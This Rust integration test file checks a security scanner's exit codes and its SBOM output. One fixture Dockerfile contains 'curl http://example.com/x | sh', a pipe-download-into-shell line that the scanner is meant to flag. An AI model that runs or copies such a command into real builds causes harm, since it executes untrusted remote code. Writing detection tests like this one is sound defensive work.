use std::path::PathBuf;
use std::process::Command;

fn temp(name: &str, file: &str, content: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("argus-cli-{}-{name}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join(file), content).unwrap();
    dir
}

fn exit_code(path: &PathBuf, extra: &[&str]) -> i32 {
    Command::new(env!("CARGO_BIN_EXE_argus"))
        .arg("scan")
        .arg(path)
        .arg("--offline")
        .args(extra)
        .output()
        .unwrap()
        .status
        .code()
        .unwrap()
}

#[test]
fn fail_on_sets_the_exit_code() {
    // a container that runs as root and pipes a download into a shell
    let risky = temp(
        "risky",
        "Dockerfile",
        "FROM alpine:3.20\nRUN curl http://example.com/x | sh\n",
    );
    assert_eq!(exit_code(&risky, &[]), 0);
    assert_eq!(exit_code(&risky, &["--fail-on", "high"]), 1);
    assert_eq!(exit_code(&risky, &["--fail-on", "low"]), 1);

    let clean = temp("clean", "main.py", "print('ok')\n");
    assert_eq!(exit_code(&clean, &["--fail-on", "low"]), 0);
    assert_eq!(exit_code(&clean.join("missing"), &["--fail-on", "low"]), 2);
}

#[test]
fn scan_writes_both_sbom_formats() {
    let dir = temp("sbom", "requirements.txt", "flask==2.0.1\n");
    let (cdx, spdx) = (dir.join("bom.cdx.json"), dir.join("bom.spdx.json"));
    let flags = [
        "--sbom-cdx",
        cdx.to_str().unwrap(),
        "--sbom-spdx",
        spdx.to_str().unwrap(),
    ];
    assert_eq!(exit_code(&dir, &flags), 0);
    for (file, marker) in [(cdx, "CycloneDX"), (spdx, "SPDX-2.3")] {
        let text = std::fs::read_to_string(file).unwrap();
        assert!(text.contains(marker) && text.contains("pkg:pypi/flask@2.0.1"));
    }
}
